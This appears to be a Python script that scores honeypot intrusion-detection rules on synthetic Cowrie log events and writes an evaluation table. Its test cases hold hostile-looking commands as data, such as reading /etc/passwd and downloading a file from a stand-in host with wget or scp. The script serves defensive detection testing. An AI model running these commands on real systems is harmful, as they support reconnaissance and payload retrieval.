"""Score the rules on labelled synthetic cases and write EVALUATION.md."""
import json
from datetime import datetime, timedelta, timezone
from detect import load, detect

START = datetime(2027, 1, 1, tzinfo=timezone.utc)


def ev(kind, sec, ip="10.0.0.1", **extra):
    return json.dumps({"eventid": "cowrie." + kind, "src_ip": ip, "session": ip,
                       "timestamp": (START + timedelta(seconds=sec)).isoformat(), **extra})


def fails(n, gap, ip="10.0.0.1"):
    return [ev("login.failed", i * gap, ip, password="p") for i in range(n)]


def commands(*items):
    return [ev("command.input", i, input=c) for i, c in enumerate(items)]


# (case, is it really malicious?, events)
CASES = [
    ("Fast guessing", True, fails(8, 2)),
    ("Slow guessing, every 2 min", True, fails(6, 120)),
    ("Spraying from 4 addresses", True, [ev("login.failed", i, f"10.0.1.{i}", password="p") for i in range(4)]),
    ("Recon after login", True, commands("whoami", "uname -a", "cat /etc/passwd")),
    ("Script download", True, commands("wget http://192.0.2.1/x")),
    ("Very slow guessing, every 20 min", True, fails(6, 1200)),
    ("Download with another tool", True, commands("scp user@192.0.2.1:x .")),
    ("One typo then success", False, fails(1, 1) + [ev("login.success", 5, password="q")]),
    ("Normal admin commands", False, commands("ls", "df -h", "uptime")),
    ("Admin checking a server", False, commands("whoami", "uname -a", "ps aux")),
    ("Admin downloading an update", False, commands("curl -O https://example.com/update")),
]


def main():
    rows, count = [], {"TP": 0, "FP": 0, "TN": 0, "FN": 0}
    for name, bad, lines in CASES:
        fired = sorted({a["rule"] for a in detect(load(lines))})
        outcome = ("TP" if fired else "FN") if bad else ("FP" if fired else "TN")
        count[outcome] += 1
        rows.append(f"| {name} | {'Yes' if bad else 'No'} | {', '.join(fired) or 'none'} | {outcome} |")
    precision = count["TP"] / (count["TP"] + count["FP"])
    recall = count["TP"] / (count["TP"] + count["FN"])
    text = "\n".join([
        "# Rule evaluation", "",
        "Small, hand-written synthetic cases. This shows behaviour and limits, not real-world accuracy.", "",
        "| Case | Malicious | Alerts | Outcome |", "| --- | --- | --- | --- |", *rows, "",
        f"**Precision:** {precision:.0%} ({count['TP']} of {count['TP'] + count['FP']} flagged cases were malicious). "
        f"**Recall:** {recall:.0%} ({count['TP']} of {count['TP'] + count['FN']} malicious cases were flagged).", "",
        "TP: correctly flagged. FP: false alarm. TN: correctly quiet. FN: missed.", ""])
    with open("EVALUATION.md", "w") as f:
        f.write(text)
    print(text)


if __name__ == "__main__":
    main()
